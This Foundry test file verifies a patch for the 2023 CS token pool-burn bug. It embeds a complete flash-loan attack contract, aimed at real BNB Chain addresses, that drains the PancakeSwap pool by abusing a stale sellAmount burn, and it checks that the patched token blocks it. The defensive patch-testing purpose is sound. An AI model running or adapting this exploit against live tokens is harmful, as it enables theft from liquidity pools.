// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the CS token (May 2023) stale-sellAmount pool burn.
//
// The fix (patch/fix.diff): the _transfer branch that used to call sync() — burning
// 80% of a stale sellAmount out of the Pancake pair — now only clears sellAmount.
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/CS.sol) compiled with the on-chain contract's exact compiler settings,
// immutables carried over; it is built by crypto-training's scripts/build-poc-patch.mjs
// and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-05-CS_exp --match-path test/CS_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface ICS is IERC20Min {
    function sellAmount() external view returns (uint256);
    function totalBurnAmount() external view returns (uint256);
}

interface IPancakePairMin {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IPancakeRouterMin {
    function swapTokensForExactTokens(
        uint256 amountOut,
        uint256 amountInMax,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);

    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IPancakeCalleeMin {
    function pancakeCall(address sender, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

IPancakePairMin constant FLASH = IPancakePairMin(0x7EFaEf62fDdCCa950418312c6C91Aef321375A00);
IPancakeRouterMin constant ROUTER = IPancakeRouterMin(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IERC20Min constant BUSD = IERC20Min(0x55d398326f99059fF775485246999027B3197955);
ICS constant CS = ICS(0x8BC6Ce23E5e2c4f0A96429E3C9d482d74171215e);
address constant POOL = 0x6BC2823De2c3718D3669C2E7036E1D888C4107a1;

/// The DeFiHackLabs attack from test/CS_exp.sol, moved into its own contract so it
/// can run against both versions.
contract CSAttacker is IPancakeCalleeMin {
    function run() external {
        FLASH.swap(80_000_000 ether, 0, address(this), bytes("123"));
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        require(msg.sender == address(FLASH));
        BUSD.approve(address(ROUTER), BUSD.balanceOf(address(this)));
        address[] memory path = new address[](2);
        path[0] = address(BUSD);
        path[1] = address(CS);
        for (uint256 i = 0; i < 99; ++i) {
            ROUTER.swapTokensForExactTokens(
                5000 ether, BUSD.balanceOf(address(this)), path, address(this), block.timestamp + 1000
            );
        }
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            BUSD.balanceOf(address(this)), 1, path, 0x382e9652AC6854B56FD41DaBcFd7A9E633f1Edd5, block.timestamp + 1000
        );
        CS.approve(address(ROUTER), CS.balanceOf(address(this)));
        path[0] = address(CS);
        path[1] = address(BUSD);
        while (CS.balanceOf(address(this)) >= 3000 ether) {
            ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
                3000 ether, 1, path, address(this), block.timestamp + 1000
            );
            CS.transfer(address(this), 2);
        }
        BUSD.transfer(msg.sender, 80_240_000 ether);
    }

    receive() external payable {}
}

contract CSPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x8bc6ce23e5e2c4f0a96429e3c9d482d74171215e.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 28_466_976);
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(CS), code);
    }

    function _attack() internal returns (CSAttacker attacker, uint256 poolBefore, uint256 poolCsBefore) {
        poolBefore = BUSD.balanceOf(POOL);
        poolCsBefore = CS.balanceOf(POOL);
        attacker = new CSAttacker();
        attacker.run();
    }

    /// Control: the unpatched token pays the attacker out of the pool.
    function test_vulnerable_exploitDrainsPool() public {
        (CSAttacker attacker, uint256 poolBefore, uint256 poolCsBefore) = _attack();
        uint256 end = BUSD.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker BUSD", end, 18);
        emit log_named_decimal_uint("vulnerable: pool BUSD lost", poolBefore - BUSD.balanceOf(POOL), 18);
        emit log_named_decimal_uint("vulnerable: pool CS left", CS.balanceOf(POOL), 18);
        emit log_named_decimal_uint("vulnerable: pool CS before", poolCsBefore, 18);
        assertGt(end, 600_000 ether, "vulnerable attack should profit");
        assertLt(BUSD.balanceOf(POOL), poolBefore, "pool should lose BUSD");
    }

    /// The patched token: the same attack reverts on the flash-loan repayment and the pool is unchanged.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = BUSD.balanceOf(POOL);
        uint256 poolCsBefore = CS.balanceOf(POOL);
        CSAttacker attacker = new CSAttacker();
        vm.expectRevert("BEP20: transfer amount exceeds balance");
        attacker.run();
        emit log_named_decimal_uint("patched: attacker BUSD", BUSD.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pool BUSD", BUSD.balanceOf(POOL), 18);
        emit log_named_decimal_uint("patched: pool CS", CS.balanceOf(POOL), 18);
        assertEq(BUSD.balanceOf(address(attacker)), 0, "attacker must keep nothing");
        assertEq(BUSD.balanceOf(POOL), poolBefore, "pool BUSD unchanged");
        assertEq(CS.balanceOf(POOL), poolCsBefore, "pool CS unchanged");
    }

    /// An honest buy, sell, and following transfer still work, and the transfer does not burn the pool.
    function test_patched_sellThenTransferLeavesThePool() public {
        _applyPatch();
        address user = makeAddr("user");
        vm.prank(address(FLASH));
        BUSD.transfer(user, 10_000 ether);

        vm.startPrank(user);
        BUSD.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(BUSD);
        path[1] = address(CS);
        ROUTER.swapTokensForExactTokens(1000 ether, 10_000 ether, path, user, block.timestamp + 1000);
        uint256 csBought = CS.balanceOf(user);
        emit log_named_decimal_uint("user CS bought", csBought, 18);
        assertGt(csBought, 900 ether, "buyer receives CS after the buy fee");

        CS.approve(address(ROUTER), type(uint256).max);
        path[0] = address(CS);
        path[1] = address(BUSD);
        uint256 busdBeforeSell = BUSD.balanceOf(user);
        uint256 pairCsBeforeSell = CS.balanceOf(POOL);
        uint256 burnedBefore = CS.totalBurnAmount();
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            100 ether, 1, path, user, block.timestamp + 1000
        );
        uint256 pairCsAfterSell = CS.balanceOf(POOL);
        emit log_named_decimal_uint("user BUSD from sell", BUSD.balanceOf(user) - busdBeforeSell, 18);
        emit log_named_decimal_uint("pair CS added by sell", pairCsAfterSell - pairCsBeforeSell, 18);
        assertGt(BUSD.balanceOf(user), busdBeforeSell, "seller receives BUSD");
        assertGt(pairCsAfterSell, pairCsBeforeSell, "the sell adds CS to the pair");
        assertEq(CS.totalBurnAmount(), burnedBefore, "the sell does not burn the pair");

        uint256 pairBusd = BUSD.balanceOf(POOL);
        CS.transfer(user, 2);
        vm.stopPrank();

        emit log_named_decimal_uint("sellAmount after self-transfer", CS.sellAmount(), 18);
        assertEq(CS.balanceOf(POOL), pairCsAfterSell, "self-transfer must not burn pool CS");
        assertEq(BUSD.balanceOf(POOL), pairBusd, "self-transfer must not move pool BUSD");
        assertEq(CS.totalBurnAmount(), burnedBefore, "self-transfer must not burn");
        assertEq(CS.sellAmount(), 0, "stale sellAmount is cleared");
    }
}
